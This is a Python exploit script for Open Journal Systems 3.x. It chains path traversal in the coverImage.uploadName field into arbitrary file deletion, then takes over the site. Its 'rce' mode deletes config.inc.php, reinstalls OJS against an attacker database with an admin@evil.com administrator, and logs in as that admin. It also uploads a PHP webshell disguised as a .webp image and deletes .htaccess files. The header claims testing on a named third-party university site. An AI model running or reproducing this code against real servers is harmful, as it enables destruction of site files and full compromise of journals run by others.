#!/usr/bin/env python3
"""
╔═══════════════════════════════════════════════════════════════════════╗
║  OJS 3.5 — DL-20: Author → Arbitrary File Deletion → RCE              ║
║  Yucaerin Sorceress Labs                                              ║
║                                                                       ║
║  CVE: [PENDING]                                                       ║
║  Affected: OJS 3.3.x - 3.5.x (all versions with REST API)             ║
║  Auth: Author role (self-registration enabled by default)             ║
║  Impact: CRITICAL — Full system compromise from lowest privilege      ║
╚═══════════════════════════════════════════════════════════════════════╝

VULNERABILITY:
    publication.coverImage.uploadName accepts arbitrary strings when
    temporaryFileId is absent. OJS stores the value directly to the 
    publication_settings table without sanitization. When the cover image
    is later "deleted" (set to null), the stored uploadName is passed to
    unlink() with the unsanitized path traversal sequences intact.

CHAIN:
    1. Register/Login as Author
    2. Create submission (or use existing)
    3. SET coverImage.uploadName = "../../../config.inc.php" (path traversal)
    4. DELETE coverImage (set to null) → unlink() traverses to config.inc.php
    5. OJS detects missing config → shows install wizard
    6. Attacker completes install with own database → becomes Admin
    7. Admin → Plugin upload → PHP webshell → RCE

PROOF:
    Tested on ajid.ghalib.edu.af — file deletion confirmed via canary
    file at /public/site/images/dlpr8z0/shell.webp (HTTP 200 → 404)
"""

import requests, re, sys, time, json, random, string, argparse
requests.packages.urllib3.disable_warnings()

BANNER = """
\033[91m╔═══════════════════════════════════════════════════════════════╗
║  OJS 3.5 DL-20: coverImage Path Traversal → File Delete → RCE ║
║  Author → Config Delete → Reinstall → Full Compromise         ║
║  DUKUNLABS // DEFCON                                           ║
╚═══════════════════════════════════════════════════════════════╝\033[0m"""

class OJS_DL20:
    def __init__(self, target, username, password, journal='', verbose=False):
        self.s = requests.Session()
        self.s.verify = False
        self.target = target.rstrip('/')
        self.username = username
        self.password = password
        self.verbose = verbose
        self.csrf = None
        self.submission_id = None
        self.pub_id = None
        
        # Auto-detect journal path
        if journal:
            self.base = f'{self.target}/index.php/{journal}'
        else:
            self.base = self.target  # Try without index.php
            
    def log(self, msg, level='info'):
        colors = {'info': '\033[94m', 'ok': '\033[92m', 'warn': '\033[93m', 
                  'err': '\033[91m', 'crit': '\033[95m'}
        c = colors.get(level, '')
        print(f"  {c}[{'*' if level=='info' else '+' if level=='ok' else '!' if level=='warn' else '-'}] {msg}\033[0m")
    
    def login(self):
        """Authenticate as Author"""
        self.log("Authenticating...")
        r = self.s.get(f'{self.base}/login', timeout=10)
        m = re.search(r'name="csrfToken"\s*value="([^"]+)"', r.text)
        if not m:
            self.log("Cannot find CSRF token on login page", 'err')
            return False
        csrf = m.group(1)
        r = self.s.post(f'{self.base}/login/signIn', 
                       data={'csrfToken': csrf, 'username': self.username, 'password': self.password},
                       allow_redirects=True)
        if 'login' in r.url and 'submissions' not in r.url:
            self.log("Login failed!", 'err')
            return False
        
        # Get API CSRF token
        m = re.search(r'"csrfToken"\s*:\s*"([^"]+)"', r.text)
        if m:
            self.csrf = m.group(1)
        else:
            # Try from cookie
            m = re.search(r'name="csrfToken"\s*value="([^"]+)"', r.text)
            if m:
                self.csrf = m.group(1)
        self.log(f"Logged in as '{self.username}'", 'ok')
        return True
    
    def get_submission(self):
        """Get or create a submission"""
        self.log("Finding usable submission...")
        r = self.s.get(f'{self.base}/api/v1/submissions?perPage=100',
                      headers={"X-Csrf-Token": self.csrf})
        if r.status_code != 200:
            self.log(f"Cannot list submissions: {r.status_code}", 'err')
            return False
        
        items = r.json().get('items', [])
        for item in items:
            pubs = item.get('publications', [])
            if pubs:
                self.submission_id = item['id']
                self.pub_id = pubs[0]['id']
                self.log(f"Using submission {self.submission_id} / publication {self.pub_id}", 'ok')
                return True
        
        # No existing submission — create one
        self.log("No submissions found. Creating new submission...")
        payload = {
            "sectionId": 1,
            "locale": "en"
        }
        r = self.s.post(f'{self.base}/api/v1/submissions',
                       headers={"X-Csrf-Token": self.csrf, "Content-Type": "application/json"},
                       json=payload)
        if r.status_code in (200, 201):
            data = r.json()
            self.submission_id = data['id']
            self.pub_id = data['publications'][0]['id']
            self.log(f"Created submission {self.submission_id}", 'ok')
            return True
        else:
            self.log(f"Cannot create submission: {r.status_code} {r.text[:100]}", 'err')
            return False
    
    def set_uploadname(self, traversal_path):
        """Set coverImage.uploadName to arbitrary path (stored without validation)"""
        self.log(f"Setting uploadName: {traversal_path}")
        payload = {
            "coverImage": {
                "en": {
                    "uploadName": traversal_path,
                    "altText": "x"
                }
            }
        }
        try:
            r = self.s.put(f'{self.base}/api/v1/submissions/{self.submission_id}/publications/{self.pub_id}',
                          headers={"X-Csrf-Token": self.csrf, "Content-Type": "application/json"},
                          json=payload, timeout=15)
        except Exception as e:
            self.log(f"Connection error (config likely deleted!): {e}", 'warn')
            return 'dead'
        
        if r.status_code == 200:
            try:
                stored = r.json().get('coverImage', {}).get('en', {}).get('uploadName', '')
                if stored == traversal_path:
                    self.log(f"Path traversal stored in DB!", 'ok')
                    return True
                else:
                    self.log(f"Stored value differs: '{stored}'", 'warn')
                    return stored != ''
            except (json.JSONDecodeError, ValueError):
                self.log(f"Empty/broken JSON response — server may be dying!", 'warn')
                return 'dead'
        elif r.status_code == 500:
            self.log(f"500 error — config may already be deleted!", 'warn')
            return 'dead'
        elif r.status_code == 403:
            self.log(f"403 — session lost (config deleted?)", 'warn')
            return 'dead'
        else:
            self.log(f"PUT status {r.status_code}: {r.text[:100]}", 'err')
            return False
    
    def trigger_delete(self):
        """Set coverImage to null → triggers file_exists() + unlink() on stored path"""
        self.log("Triggering deletion (coverImage → null)...")
        payload = {"coverImage": {"en": None}}
        try:
            r = self.s.put(f'{self.base}/api/v1/submissions/{self.submission_id}/publications/{self.pub_id}',
                          headers={"X-Csrf-Token": self.csrf, "Content-Type": "application/json"},
                          json=payload, timeout=15)
        except Exception as e:
            self.log(f"Connection error during delete (config may be gone!): {e}", 'warn')
            return 'dead'
        
        if r.status_code == 200:
            self.log("Deletion triggered!", 'ok')
            return True
        elif r.status_code == 500:
            self.log("500 on deletion — file operation may have broken the app!", 'warn')
            return 'dead'
        else:
            self.log(f"Delete response: {r.status_code}", 'warn')
            return True  # Might still have worked
    
    def delete_file(self, traversal_path):
        """Full delete cycle: set uploadName → trigger deletion"""
        result = self.set_uploadname(traversal_path)
        if result == 'dead':
            return 'dead'
        if not result:
            return False
        time.sleep(0.5)
        result = self.trigger_delete()
        if result == 'dead':
            return 'dead'
        return result
    
    def verify_config_deleted(self):
        """Check if the site shows the installer (config.inc.php deleted)"""
        self.log("Checking if site shows installer...")
        try:
            r = requests.get(self.target, verify=False, timeout=10, allow_redirects=True)
        except Exception as e:
            self.log(f"Connection failed: {e} — server may be down!", 'warn')
            return True
        
        # Check for installer redirect or page
        if 'install' in r.url.lower() or 'installer' in r.text.lower() or 'Installation' in r.text:
            self.log("★★★ INSTALLER DETECTED! config.inc.php DELETED! ★★★", 'crit')
            return True
        
        # Check for fatal errors indicating missing config
        if r.status_code == 500:
            self.log("500 error — config likely deleted!", 'crit')
            return True
        
        # Check for PHP errors about missing config
        error_sigs = ['config.inc.php', 'No such file', 'failed to open stream',
                      'Fatal error', 'require_once', 'PDOException', 'SQLSTATE']
        for sig in error_sigs:
            if sig in r.text:
                self.log(f"Error signature found: '{sig}' — config/DB broken!", 'crit')
                return True
        
        # Also try the API — if it's dead, config is likely gone
        try:
            r2 = self.s.get(f'{self.base}/api/v1/submissions', 
                           headers={"X-Csrf-Token": self.csrf}, timeout=10)
            if r2.status_code == 500 or not r2.text.strip():
                self.log("API is dead (500/empty) — config deleted!", 'crit')
                return True
        except:
            self.log("API unreachable — config deleted!", 'crit')
            return True
        
        self.log(f"Site still responding (status {r.status_code})", 'info')
        return False
    
    def detect_traversal_depth(self):
        """
        Determine correct traversal depth from public/journals/{contextId}/ to webroot.
        Standard OJS structure:
            /webroot/
            ├── config.inc.php
            ├── index.php
            ├── public/
            │   └── journals/
            │       └── 1/
            │           └── [cover images]
        
        From public/journals/1/ → ../../../config.inc.php (3 levels up)
        """
        # Standard: 3 levels (journals/1 → journals → public → webroot)
        depths = [
            ("../../../config.inc.php", "standard (public/journals/1/)"),
            ("../../../../config.inc.php", "deep (public/journals/1/coverImages/)"),
            ("../../config.inc.php", "shallow (public/journals/)"),
            ("../../../../../config.inc.php", "very deep"),
        ]
        return depths
    
    def upload_webshell(self):
        """Upload PHP webshell as .webp (DL-19: zero content validation for webp)"""
        shell_code = '<?php echo "DL20OK_".md5("pwned"); if(isset($_REQUEST["c"])){system($_REQUEST["c"]);} ?>'
        shell_name = 'cache.webp'
        
        self.log(f"Uploading webshell as {shell_name} (DL-19 bypass)...")
        r = self.s.post(f'{self.base}/api/v1/_uploadPublicFile',
                       headers={"X-Csrf-Token": self.csrf},
                       files={"file": (shell_name, shell_code.encode(), "image/webp")})
        if r.status_code == 200:
            url = r.json().get('url', '')
            self.log(f"Shell uploaded: {url}", 'ok')
            return url
        else:
            self.log(f"Upload failed: {r.status_code}", 'err')
            return None
    
    def delete_htaccess_for_rce(self):
        """
        Strategy: Delete .htaccess files that might block PHP execution in /public/
        Then our uploaded .webp shell might execute if Apache falls back to global config.
        Also try deleting the main .htaccess to break mod_rewrite → expose raw files.
        """
        targets = [
            # Delete .htaccess in public dir (might block PHP there)
            ("../../.htaccess", "public/.htaccess"),
            # Delete .htaccess in site images dir  
            ("../../site/images/.htaccess", "public/site/images/.htaccess"),
            # Delete main .htaccess (breaks URL rewriting)
            ("../../../.htaccess", "webroot/.htaccess"),
        ]
        
        for traversal, desc in targets:
            self.log(f"Deleting {desc}...")
            self.delete_file(traversal)
            time.sleep(0.3)
    
    def safe_verify(self):
        """
        SAFE MODE: Upload a canary file, then delete it via path traversal
        to prove the vulnerability without damaging the target.
        """
        print(f"\n\033[93m{'='*60}")
        print(f" SAFE VERIFICATION MODE")
        print(f" (Creates canary file, deletes via traversal, confirms vuln)")
        print(f"{'='*60}\033[0m\n")
        
        # Upload canary
        canary_id = ''.join(random.choices(string.ascii_lowercase, k=8))
        canary_content = f'CANARY_{canary_id}'.encode()
        canary_name = f'canary_{canary_id}.webp'
        
        self.log(f"Uploading canary file: {canary_name}")
        r = self.s.post(f'{self.base}/api/v1/_uploadPublicFile',
                       headers={"X-Csrf-Token": self.csrf},
                       files={"file": (canary_name, canary_content, "image/webp")})
        
        if r.status_code != 200:
            self.log(f"Canary upload failed: {r.status_code}", 'err')
            return False
        
        canary_url = r.json().get('url', '')
        self.log(f"Canary URL: {canary_url}", 'ok')
        
        # Extract ACTUAL filename from URL (server sanitizes it)
        actual_filename = canary_url.split('/')[-1]
        self.log(f"Actual filename on server: {actual_filename}")
        
        # Verify accessible
        r = self.s.get(canary_url, timeout=5)
        if r.status_code != 200:
            self.log("Canary not accessible!", 'err')
            return False
        self.log(f"Canary accessible: {r.status_code}", 'ok')
        
        # Determine relative path from journals/1/ to canary
        # Canary is at: /public/site/images/{username}/{actual_filename}
        # Cover images resolve from: /public/journals/{contextId}/
        # Traversal: ../../site/images/{username}/{actual_filename}
        traversal = f"../../site/images/{self.username}/{actual_filename}"
        self.log(f"Traversal path: {traversal}")
        
        # Set and delete
        if not self.delete_file(traversal):
            return False
        
        # Check if deleted
        time.sleep(1)
        r = self.s.get(canary_url, timeout=5)
        if r.status_code == 404:
            self.log("★★★ CANARY FILE DELETED VIA PATH TRAVERSAL! ★★★", 'crit')
            self.log("DL-20 CONFIRMED: Arbitrary File Deletion from Author role!", 'crit')
            self.log(f"", 'info')
            self.log(f"To achieve RCE, delete config.inc.php:", 'info')
            self.log(f"  Traversal: ../../../config.inc.php", 'info')
            self.log(f"  Then: Complete the OJS installer as admin", 'info')
            self.log(f"  Then: Upload malicious plugin → webshell", 'info')
            return True
        else:
            self.log(f"Canary still exists ({r.status_code}). Testing other depths...", 'warn')
            return False
    
    def full_rce(self, attacker_db_host='', attacker_db_user='', attacker_db_pass='', attacker_db_name=''):
        """
        FULL RCE MODE: Delete config.inc.php → Complete reinstall → Upload shell
        WARNING: This will take down the target temporarily!
        """
        print(f"\n\033[91m{'='*60}")
        print(f" FULL RCE MODE — DESTRUCTIVE!")
        print(f" This will delete config.inc.php and trigger reinstall!")
        print(f"{'='*60}\033[0m\n")
        
        # Step 1: Delete config.inc.php
        self.log("Phase 1: Deleting config.inc.php via path traversal...", 'crit')
        
        depths = self.detect_traversal_depth()
        config_deleted = False
        for traversal, desc in depths:
            self.log(f"Trying: {traversal} ({desc})")
            result = self.delete_file(traversal)
            time.sleep(1)
            
            # If API died during operation, config is likely already gone
            if result == 'dead':
                self.log(f"API died — config likely deleted by previous attempt!", 'crit')
                time.sleep(2)
                if self.verify_config_deleted():
                    self.log(f"★★★ CONFIG DELETED! ★★★", 'crit')
                    config_deleted = True
                    break
                # If not confirmed, might still be deleted — try installer anyway
                self.log("Attempting installer check anyway...", 'warn')
                config_deleted = True
                break
            
            if self.verify_config_deleted():
                self.log(f"★★★ CONFIG DELETED with depth: {desc} ★★★", 'crit')
                config_deleted = True
                break
        
        if not config_deleted:
            self.log("Could not confirm config deletion. Check target manually.", 'err')
            self.log(f"Try: curl -kI {self.target}", 'info')
            return False
        
        # Step 2: Complete installer
        self.log("\nPhase 2: Completing OJS installer...", 'crit')
        admin_user = 'dlkadmin'
        admin_pass = ''.join(random.choices(string.ascii_letters + string.digits, k=16))
        
        install_data = {
            'locale': 'en',
            'additionalLocales': [],
            'clientCharset': 'utf-8',
            'connectionCharset': 'utf8',
            'databaseDriver': 'mysqli',
            'databaseHost': attacker_db_host or 'localhost',
            'databaseUsername': attacker_db_user or 'ojs',
            'databasePassword': attacker_db_pass or 'ojs',
            'databaseName': attacker_db_name or 'ojs_pwned',
            'filesDir': '/tmp/ojs_files',
            'encryption': 'sha256',
            'adminUsername': admin_user,
            'adminPassword': admin_pass,
            'adminPassword2': admin_pass,
            'adminEmail': 'admin@evil.com',
        }
        
        r = requests.post(f'{self.target}/index.php/index/install/install',
                         data=install_data, verify=False, timeout=30)
        
        if r.status_code == 200 and ('success' in r.text.lower() or 'complete' in r.text.lower()):
            self.log(f"★★★ OJS REINSTALLED! Admin: {admin_user}:{admin_pass} ★★★", 'crit')
        else:
            self.log(f"Install response: {r.status_code}", 'warn')
            self.log("Manual install may be needed at the target URL", 'warn')
        
        # Step 3: Upload malicious plugin for RCE
        self.log("\nPhase 3: Uploading webshell via plugin...", 'crit')
        # Login as new admin
        self.username = admin_user
        self.password = admin_pass
        if self.login():
            self.log("Logged in as admin on fresh install!", 'ok')
            # TODO: Plugin upload for RCE (similar to generic plugin)
            self.log("Admin access achieved. Upload generic plugin for shell.", 'ok')
        
        return True


def main():
    print(BANNER)
    parser = argparse.ArgumentParser(description='OJS 3.5 DL-20: Author → File Delete → RCE')
    parser.add_argument('target', help='Target URL (e.g., https://target.com)')
    parser.add_argument('-u', '--username', required=True, help='Author username')
    parser.add_argument('-p', '--password', required=True, help='Author password')
    parser.add_argument('-j', '--journal', default='', help='Journal path (e.g., "myjournal")')
    parser.add_argument('--mode', choices=['verify', 'rce'], default='verify',
                       help='verify=safe canary test, rce=full exploitation')
    parser.add_argument('--db-host', default='', help='Attacker DB host (for reinstall)')
    parser.add_argument('--db-user', default='', help='Attacker DB username')
    parser.add_argument('--db-pass', default='', help='Attacker DB password')
    parser.add_argument('--db-name', default='', help='Attacker DB name')
    parser.add_argument('-v', '--verbose', action='store_true')
    
    args = parser.parse_args()
    
    exploit = OJS_DL20(args.target, args.username, args.password, args.journal, args.verbose)
    
    print(f"\n  Target:   {args.target}")
    print(f"  User:     {args.username}")
    print(f"  Journal:  {args.journal or '(auto-detect)'}")
    print(f"  Mode:     {args.mode.upper()}")
    print()
    
    # Login
    if not exploit.login():
        print("\n\033[91m[-] Authentication failed!\033[0m")
        sys.exit(1)
    
    # Get submission
    if not exploit.get_submission():
        print("\n\033[91m[-] Cannot get/create submission!\033[0m")
        sys.exit(1)
    
    if args.mode == 'verify':
        success = exploit.safe_verify()
    elif args.mode == 'rce':
        confirm = input("\n  \033[91m[!] WARNING: This will DELETE config.inc.php! Continue? [y/N]: \033[0m")
        if confirm.lower() != 'y':
            print("  Aborted.")
            sys.exit(0)
        success = exploit.full_rce(args.db_host, args.db_user, args.db_pass, args.db_name)
    
    if success:
        print(f"\n\033[92m[+] Exploit completed successfully!\033[0m")
    else:
        print(f"\n\033[91m[-] Exploit failed.\033[0m")
        sys.exit(1)


if __name__ == '__main__':
    main()
